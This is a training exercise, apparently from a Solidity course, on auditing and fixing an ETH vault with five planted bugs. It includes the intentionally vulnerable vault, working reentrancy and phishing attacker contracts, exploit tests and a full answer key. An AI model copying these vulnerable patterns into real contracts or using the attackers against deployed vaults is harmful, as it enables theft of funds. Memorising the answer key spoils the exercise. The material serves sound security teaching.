# Problem 0750: Audit and Fix Capstone: Five Planted Bugs

- **Difficulty:** Hard
- **Topics:** smart contract audit, reentrancy, access control, `tx.origin`, signature replay across contracts and chains, signature malleability, exploit tests, Foundry `sign`, `prank` and `chainId`
- **Source:** Original · [Solidity: security considerations](https://docs.soliditylang.org/en/latest/security-considerations.html), [EIP-2: Homestead hard-fork changes](https://eips.ethereum.org/EIPS/eip-2), [Foundry: sign](https://getfoundry.sh/reference/cheatcodes/sign)

## Real-world context

**From job descriptions:** a Solana security tooling role that lists attack vectors together with unit and integration tests among its work ([Asymmetric Research: Rust Security Tooling/Automation Engineer](https://jobs.solana.com/companies/asymmetric-research-2/jobs/55491829-rust-security-tooling-automation-engineer)).

An audit finding is only convincing when an exploit test succeeds against the vulnerable code and the same test fails against the fix. This capstone is that workflow: read a contract, find five bugs, and make five exploit tests stop working without breaking honest users.

## Problem

`AuditVault0750` is an ETH vault. Users `deposit()` and `withdraw()` their whole balance; the owner funds and sweeps a `treasury`; a trusted `signer` (the backend) issues signed vouchers that pay a recipient from the treasury. It contains exactly five planted bugs, one per class:

1. **reentrancy** in `withdraw()`;
2. **missing access control** on one admin function;
3. **`tx.origin` authentication** in the owner check;
4. **signature replay**: a voucher signature issued for one vault deployment or one chain is accepted by another;
5. **signature malleability**: a voucher can be redeemed twice using a second, equivalent signature.

`VulnerableVault0750` is an untouched copy with the same bugs. The five exploit tests in `AuditVaultTest0750` first run an attack against that copy and assert that it works, then run the same attack against `AuditVault0750` and assert that it fails, and finally check that an honest user still gets served. The starter `AuditVault0750` is identical to the vulnerable copy: your job is to fix it.

Rules for the fix:

- Keep every function signature, error, event and state variable of `IVault0750`; only change the code inside the functions. The tests call exactly this interface.
- Failing owner checks revert with `NotOwner(msg.sender)`.
- `voucherDigest(id, to, amount)` is the hash that the `signer` signs; the tests ask the contract for it. A fixed digest must bind the contract address and `block.chainid`.
- A voucher (`id`, `to`, `amount`) pays at most once, however its signature is written (the tests try the malleable twin `(flipped v, r, n - s)` of a valid signature: 27 becomes 28 and 28 becomes 27).
- A reentrant `withdraw()` must not pay more than the caller's own deposit; other depositors are never touched.

## Examples

```text
reentrancy:   attacker deposits 1 ETH, victims hold 10 ETH
  vulnerable: attacker ends with 11 ETH, vault with 0        fixed: attacker 1 ETH, vault 10 ETH
access:       a stranger calls setSigner(own key), signs a voucher for 5 ETH
  vulnerable: the stranger takes 5 ETH                       fixed: setSigner reverts NotOwner(stranger)
tx.origin:    the owner is lured into calling an "airdrop" contract that calls sweepTreasury(attacker)
  vulnerable: the treasury (5 ETH) goes to the attacker      fixed: reverts NotOwner(attackerContract)
replay:       a voucher signed for vault A is submitted to vault B, or after vm.chainId(1)
  vulnerable: both pay                                       fixed: both fail
malleability: redeem voucher 7 with (v, r, s), then again with (v', r, n - s)
  vulnerable: pays twice (the "used" set is keyed by signature bytes)   fixed: the second call fails
```

## Constraints

- Solidity 0.8.28+, no libraries: use the `ecrecover` precompile as the code does.
- Do not edit `VulnerableVault0750`, the interface, the attacker contracts or the tests.

## Hints

1. Read the two voucher functions together with their digest: what exactly does the signer commit to, and what exactly does the contract remember as "used"?
2. For the reentrancy, ask which of the two lines of `withdraw()` that touch the caller's balance and the caller's wallet must come first (checks, effects, interactions).
3. For the owner check, think about who `tx.origin` is when the owner calls a malicious contract that calls the vault.

## Starter code

Write your code in [`solidity/src/practice/p0750_audit_and_fix_capstone.sol`](../solidity/src/practice/p0750_audit_and_fix_capstone.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p0750_audit_and_fix_capstone.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IVault0750 {
    error NotOwner(address caller);
    error NothingToWithdraw();
    error TransferFailed();
    error InvalidSignature();
    error AlreadyRedeemed(bytes32 key);
    error InsufficientTreasury(uint256 available, uint256 requested);

    event Withdrawn(address indexed account, uint256 amount);

    function owner() external view returns (address);
    function signer() external view returns (address);
    function treasury() external view returns (uint256);
    function balances(address account) external view returns (uint256);
    function deposit() external payable;
    function withdraw() external;
    function fundTreasury() external payable;
    function setSigner(address newSigner) external;
    function sweepTreasury(address payable to) external;
    function voucherDigest(uint256 id, address to, uint256 amount) external view returns (bytes32);
    function redeemVoucher(uint256 id, address payable to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external;
}

/// An untouched copy of the starter contract. The exploit tests attack it to prove that the bugs are real. Given.
contract VulnerableVault0750 is IVault0750 {
    address public owner;
    address public signer;
    uint256 public treasury;
    mapping(address => uint256) public balances;
    mapping(bytes32 => bool) public redeemed;

    constructor(address signer_) {
        owner = msg.sender;
        signer = signer_;
    }

    modifier onlyOwner() {
        if (tx.origin != owner) revert NotOwner(msg.sender);
        _;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        emit Withdrawn(msg.sender, amount);
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
    }

    function fundTreasury() external payable {
        treasury += msg.value;
    }

    function setSigner(address newSigner) external {
        signer = newSigner;
    }

    function sweepTreasury(address payable to) external onlyOwner {
        uint256 amount = treasury;
        treasury = 0;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }

    function voucherDigest(uint256 id, address to, uint256 amount) public pure returns (bytes32) {
        return keccak256(abi.encode(id, to, amount));
    }

    function redeemVoucher(uint256 id, address payable to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external {
        bytes32 digest = voucherDigest(id, to, amount);
        address recovered = ecrecover(digest, v, r, s);
        if (recovered == address(0) || recovered != signer) revert InvalidSignature();
        bytes32 key = keccak256(abi.encode(v, r, s));
        if (redeemed[key]) revert AlreadyRedeemed(key);
        redeemed[key] = true;
        if (amount > treasury) revert InsufficientTreasury(treasury, amount);
        treasury -= amount;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }
}

/// The contract under test: FIX IT. It starts out identical to `VulnerableVault0750`.
contract AuditVault0750 is IVault0750 {
    address public owner;
    address public signer;
    uint256 public treasury;
    mapping(address => uint256) public balances;
    mapping(bytes32 => bool) public redeemed;

    constructor(address signer_) {
        owner = msg.sender;
        signer = signer_;
    }

    modifier onlyOwner() {
        if (tx.origin != owner) revert NotOwner(msg.sender);
        _;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        emit Withdrawn(msg.sender, amount);
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
    }

    function fundTreasury() external payable {
        treasury += msg.value;
    }

    function setSigner(address newSigner) external {
        signer = newSigner;
    }

    function sweepTreasury(address payable to) external onlyOwner {
        uint256 amount = treasury;
        treasury = 0;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }

    function voucherDigest(uint256 id, address to, uint256 amount) public view returns (bytes32) {
        return keccak256(abi.encode(id, to, amount));
    }

    function redeemVoucher(uint256 id, address payable to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external {
        bytes32 digest = voucherDigest(id, to, amount);
        address recovered = ecrecover(digest, v, r, s);
        if (recovered == address(0) || recovered != signer) revert InvalidSignature();
        bytes32 key = keccak256(abi.encode(v, r, s));
        if (redeemed[key]) revert AlreadyRedeemed(key);
        redeemed[key] = true;
        if (amount > treasury) revert InsufficientTreasury(treasury, amount);
        treasury -= amount;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }
}

/// Deposits, then withdraws and re-enters `withdraw()` from `receive()` while the vault still has funds. Given.
contract ReentrancyAttacker0750 {
    IVault0750 public immutable vault;

    constructor(IVault0750 vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            try vault.withdraw() {} catch {}
        }
    }
}

/// A "free airdrop" contract: when the owner calls it, it calls the vault on the owner's behalf. Given.
contract PhishingAttacker0750 {
    IVault0750 public immutable vault;

    constructor(IVault0750 vault_) {
        vault = vault_;
    }

    function claimAirdrop() external {
        vault.sweepTreasury(payable(address(this)));
    }

    receive() external payable {}
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract AuditVaultTest0750 is Test {
    uint256 internal constant SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    address internal owner;
    address internal victim;
    address internal stranger;
    address internal recipient;
    address internal signerAddr;
    uint256 internal signerKey;

    function setUp() public {
        owner = makeAddr("owner");
        victim = makeAddr("victim");
        stranger = makeAddr("stranger");
        recipient = makeAddr("recipient");
        (signerAddr, signerKey) = makeAddrAndKey("signer");
        vm.deal(address(this), 1_000 ether);
        vm.deal(victim, 100 ether);
    }

    function _vulnerable() internal returns (IVault0750) {
        vm.prank(owner);
        return new VulnerableVault0750(signerAddr);
    }

    function _target() internal returns (IVault0750) {
        vm.prank(owner);
        return new AuditVault0750(signerAddr);
    }

    function _sign(IVault0750 vault, uint256 id, uint256 amount) internal view returns (uint8, bytes32, bytes32) {
        return vm.sign(signerKey, vault.voucherDigest(id, recipient, amount));
    }

    function _redeem(IVault0750 vault, uint256 id, uint256 amount, uint8 v, bytes32 r, bytes32 s)
        internal
        returns (bool ok)
    {
        (ok,) = address(vault).call(abi.encodeCall(IVault0750.redeemVoucher, (id, payable(recipient), amount, v, r, s)));
    }

    function _twin(uint8 v, bytes32 s) internal pure returns (uint8, bytes32) {
        return (v == 27 ? 28 : 27, bytes32(SECP256K1_N - uint256(s)));
    }

    function _attackReentrancy(IVault0750 vault) internal returns (ReentrancyAttacker0750 attacker) {
        vm.prank(victim);
        vault.deposit{value: 10 ether}();
        attacker = new ReentrancyAttacker0750(vault);
        attacker.attack{value: 1 ether}();
    }

    function test_bug1_reentrancy_drains_the_vulnerable_vault_but_not_the_fixed_one() public {
        IVault0750 vulnerable = _vulnerable();
        ReentrancyAttacker0750 thief = _attackReentrancy(vulnerable);
        assertEq(address(thief).balance, 11 ether, "exploit works on the vulnerable copy");
        assertEq(address(vulnerable).balance, 0);

        IVault0750 fixedVault = _target();
        ReentrancyAttacker0750 failed = _attackReentrancy(fixedVault);
        assertEq(address(failed).balance, 1 ether, "the attacker only gets its own deposit back");
        assertEq(address(fixedVault).balance, 10 ether);
        assertEq(fixedVault.balances(victim), 10 ether);

        uint256 victimBefore = victim.balance;
        vm.prank(victim);
        fixedVault.withdraw();
        assertEq(victim.balance, victimBefore + 10 ether);
    }

    function test_bug2_anyone_can_replace_the_signer_of_the_vulnerable_vault() public {
        (address strangerSigner, uint256 strangerKey) = makeAddrAndKey("strangerSigner");

        IVault0750 vulnerable = _vulnerable();
        vulnerable.fundTreasury{value: 5 ether}();
        vm.prank(stranger);
        vulnerable.setSigner(strangerSigner);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(strangerKey, vulnerable.voucherDigest(1, stranger, 5 ether));
        vulnerable.redeemVoucher(1, payable(stranger), 5 ether, v, r, s);
        assertEq(stranger.balance, 5 ether, "exploit works on the vulnerable copy");

        IVault0750 fixedVault = _target();
        fixedVault.fundTreasury{value: 5 ether}();
        vm.expectRevert(abi.encodeWithSelector(IVault0750.NotOwner.selector, stranger));
        vm.prank(stranger);
        fixedVault.setSigner(strangerSigner);
        assertEq(fixedVault.signer(), signerAddr);

        vm.prank(owner);
        fixedVault.setSigner(strangerSigner);
        assertEq(fixedVault.signer(), strangerSigner);
    }

    function test_bug3_tx_origin_lets_a_phishing_contract_sweep_the_treasury() public {
        IVault0750 vulnerable = _vulnerable();
        vulnerable.fundTreasury{value: 5 ether}();
        PhishingAttacker0750 phishing = new PhishingAttacker0750(vulnerable);
        vm.prank(owner, owner);
        phishing.claimAirdrop();
        assertEq(address(phishing).balance, 5 ether, "exploit works on the vulnerable copy");

        IVault0750 fixedVault = _target();
        fixedVault.fundTreasury{value: 5 ether}();
        PhishingAttacker0750 failed = new PhishingAttacker0750(fixedVault);
        vm.expectRevert(abi.encodeWithSelector(IVault0750.NotOwner.selector, address(failed)));
        vm.prank(owner, owner);
        failed.claimAirdrop();
        assertEq(fixedVault.treasury(), 5 ether);

        vm.prank(owner);
        fixedVault.sweepTreasury(payable(owner));
        assertEq(owner.balance, 5 ether);
    }

    function test_bug4_a_voucher_is_replayable_on_another_vault_and_on_another_chain() public {
        // Vulnerable copies: one signature pays on two deployments, and again on another chain.
        IVault0750 vulnA = _vulnerable();
        IVault0750 vulnB = _vulnerable();
        vulnA.fundTreasury{value: 5 ether}();
        vulnB.fundTreasury{value: 5 ether}();
        (uint8 v, bytes32 r, bytes32 s) = _sign(vulnA, 1, 1 ether);
        assertTrue(_redeem(vulnA, 1, 1 ether, v, r, s));
        assertTrue(_redeem(vulnB, 1, 1 ether, v, r, s), "replay on the sibling vault works");
        (v, r, s) = _sign(vulnA, 2, 1 ether);
        vm.chainId(1);
        assertTrue(_redeem(vulnA, 2, 1 ether, v, r, s), "replay on another chain works");
        assertEq(recipient.balance, 3 ether);
        vm.chainId(31337);
        vm.deal(recipient, 0);

        // Fixed vaults: a signature is valid for one vault on one chain only.
        IVault0750 fixedA = _target();
        IVault0750 fixedB = _target();
        fixedA.fundTreasury{value: 5 ether}();
        fixedB.fundTreasury{value: 5 ether}();
        (v, r, s) = _sign(fixedA, 1, 1 ether);
        assertTrue(_redeem(fixedA, 1, 1 ether, v, r, s), "the honest redemption still works");
        assertFalse(_redeem(fixedB, 1, 1 ether, v, r, s), "other vault");
        (v, r, s) = _sign(fixedA, 2, 1 ether);
        vm.chainId(1);
        assertFalse(_redeem(fixedA, 2, 1 ether, v, r, s), "other chain");
        assertEq(recipient.balance, 1 ether);
        assertEq(fixedB.treasury(), 5 ether);
    }

    function test_bug5_a_malleable_twin_signature_redeems_a_voucher_twice() public {
        IVault0750 vulnerable = _vulnerable();
        vulnerable.fundTreasury{value: 5 ether}();
        (uint8 v, bytes32 r, bytes32 s) = _sign(vulnerable, 7, 1 ether);
        assertLe(uint256(s), SECP256K1_N / 2, "vm.sign returns the canonical low-s signature");
        assertTrue(_redeem(vulnerable, 7, 1 ether, v, r, s));
        assertFalse(_redeem(vulnerable, 7, 1 ether, v, r, s), "the plain replay is blocked");
        (uint8 v2, bytes32 s2) = _twin(v, s);
        assertTrue(_redeem(vulnerable, 7, 1 ether, v2, r, s2), "the twin signature bypasses the used-set");
        assertEq(recipient.balance, 2 ether, "exploit works on the vulnerable copy");

        vm.deal(recipient, 0);
        IVault0750 fixedVault = _target();
        fixedVault.fundTreasury{value: 5 ether}();
        (v, r, s) = _sign(fixedVault, 7, 1 ether);
        assertTrue(_redeem(fixedVault, 7, 1 ether, v, r, s), "the honest redemption still works");
        assertFalse(_redeem(fixedVault, 7, 1 ether, v, r, s), "the plain replay is blocked");
        (v2, s2) = _twin(v, s);
        assertFalse(_redeem(fixedVault, 7, 1 ether, v2, r, s2), "the twin signature must not pay again");
        assertEq(recipient.balance, 1 ether);
        assertEq(fixedVault.treasury(), 4 ether);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** each bug has a one-line fix. (1) Zero the balance before sending ether (checks-effects-interactions); the event also moves after the call. (2) Put `onlyOwner` on `setSigner`. (3) Compare `msg.sender`, not `tx.origin`, with the owner. (4) Hash `address(this)` and `block.chainid` into the voucher digest (the same idea as the EIP-712 domain separator) so a signature is valid for one contract on one chain. (5) Mark vouchers as used by the digest, not by the signature bytes: for every valid `(r, s, v)` there is a second valid `(r, n - s, v')` for the same message, so a "used signature" set can be bypassed (EIP-2 rejects high-`s` for transactions; contracts need their own rule, e.g. OpenZeppelin's `ECDSA`).

**Solidity concepts:**

- Checks-effects-interactions and why a low-level `call` hands control to the receiver
  ([reentrancy](https://docs.soliditylang.org/en/latest/security-considerations.html#reentrancy)).
- `tx.origin` is the externally owned account that started the transaction, never use it for authorisation
  ([tx.origin](https://docs.soliditylang.org/en/latest/security-considerations.html#tx-origin)).
- `ecrecover` returns `address(0)` for an invalid signature and accepts both `s` and `n - s`
  ([mathematical and cryptographic functions](https://docs.soliditylang.org/en/latest/units-and-global-variables.html#mathematical-and-cryptographic-functions)).
- Foundry: `vm.sign(key, digest)` signs, `vm.prank(sender, origin)` sets `msg.sender` and `tx.origin`, `vm.chainId` changes the chain
  ([sign](https://getfoundry.sh/reference/cheatcodes/sign)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IVault0750 {
    error NotOwner(address caller);
    error NothingToWithdraw();
    error TransferFailed();
    error InvalidSignature();
    error AlreadyRedeemed(bytes32 key);
    error InsufficientTreasury(uint256 available, uint256 requested);

    event Withdrawn(address indexed account, uint256 amount);

    function owner() external view returns (address);
    function signer() external view returns (address);
    function treasury() external view returns (uint256);
    function balances(address account) external view returns (uint256);
    function deposit() external payable;
    function withdraw() external;
    function fundTreasury() external payable;
    function setSigner(address newSigner) external;
    function sweepTreasury(address payable to) external;
    function voucherDigest(uint256 id, address to, uint256 amount) external view returns (bytes32);
    function redeemVoucher(uint256 id, address payable to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external;
}

/// An untouched copy of the starter contract. The exploit tests attack it to prove that the bugs are real. Given.
contract VulnerableVault0750 is IVault0750 {
    address public owner;
    address public signer;
    uint256 public treasury;
    mapping(address => uint256) public balances;
    mapping(bytes32 => bool) public redeemed;

    constructor(address signer_) {
        owner = msg.sender;
        signer = signer_;
    }

    modifier onlyOwner() {
        if (tx.origin != owner) revert NotOwner(msg.sender);
        _;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        emit Withdrawn(msg.sender, amount);
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
    }

    function fundTreasury() external payable {
        treasury += msg.value;
    }

    function setSigner(address newSigner) external {
        signer = newSigner;
    }

    function sweepTreasury(address payable to) external onlyOwner {
        uint256 amount = treasury;
        treasury = 0;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }

    function voucherDigest(uint256 id, address to, uint256 amount) public pure returns (bytes32) {
        return keccak256(abi.encode(id, to, amount));
    }

    function redeemVoucher(uint256 id, address payable to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external {
        bytes32 digest = voucherDigest(id, to, amount);
        address recovered = ecrecover(digest, v, r, s);
        if (recovered == address(0) || recovered != signer) revert InvalidSignature();
        bytes32 key = keccak256(abi.encode(v, r, s));
        if (redeemed[key]) revert AlreadyRedeemed(key);
        redeemed[key] = true;
        if (amount > treasury) revert InsufficientTreasury(treasury, amount);
        treasury -= amount;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }
}

/// The contract under test: FIX IT. It starts out identical to `VulnerableVault0750`.
contract AuditVault0750 is IVault0750 {
    address public owner;
    address public signer;
    uint256 public treasury;
    mapping(address => uint256) public balances;
    mapping(bytes32 => bool) public redeemed;

    constructor(address signer_) {
        owner = msg.sender;
        signer = signer_;
    }

    modifier onlyOwner() {
        if (msg.sender != owner) revert NotOwner(msg.sender);
        _;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        balances[msg.sender] = 0;
        (bool ok,) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        emit Withdrawn(msg.sender, amount);
    }

    function fundTreasury() external payable {
        treasury += msg.value;
    }

    function setSigner(address newSigner) external onlyOwner {
        signer = newSigner;
    }

    function sweepTreasury(address payable to) external onlyOwner {
        uint256 amount = treasury;
        treasury = 0;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }

    function voucherDigest(uint256 id, address to, uint256 amount) public view returns (bytes32) {
        return keccak256(abi.encode(address(this), block.chainid, id, to, amount));
    }

    function redeemVoucher(uint256 id, address payable to, uint256 amount, uint8 v, bytes32 r, bytes32 s) external {
        bytes32 digest = voucherDigest(id, to, amount);
        address recovered = ecrecover(digest, v, r, s);
        if (recovered == address(0) || recovered != signer) revert InvalidSignature();
        bytes32 key = digest;
        if (redeemed[key]) revert AlreadyRedeemed(key);
        redeemed[key] = true;
        if (amount > treasury) revert InsufficientTreasury(treasury, amount);
        treasury -= amount;
        (bool ok,) = to.call{value: amount}("");
        if (!ok) revert TransferFailed();
    }
}

/// Deposits, then withdraws and re-enters `withdraw()` from `receive()` while the vault still has funds. Given.
contract ReentrancyAttacker0750 {
    IVault0750 public immutable vault;

    constructor(IVault0750 vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            try vault.withdraw() {} catch {}
        }
    }
}

/// A "free airdrop" contract: when the owner calls it, it calls the vault on the owner's behalf. Given.
contract PhishingAttacker0750 {
    IVault0750 public immutable vault;

    constructor(IVault0750 vault_) {
        vault = vault_;
    }

    function claimAirdrop() external {
        vault.sweepTreasury(payable(address(this)));
    }

    receive() external payable {}
}
```

Full tested solution: [`solidity/src/solutions/p0750_audit_and_fix_capstone.sol`](../solidity/src/solutions/p0750_audit_and_fix_capstone.sol)

</details>
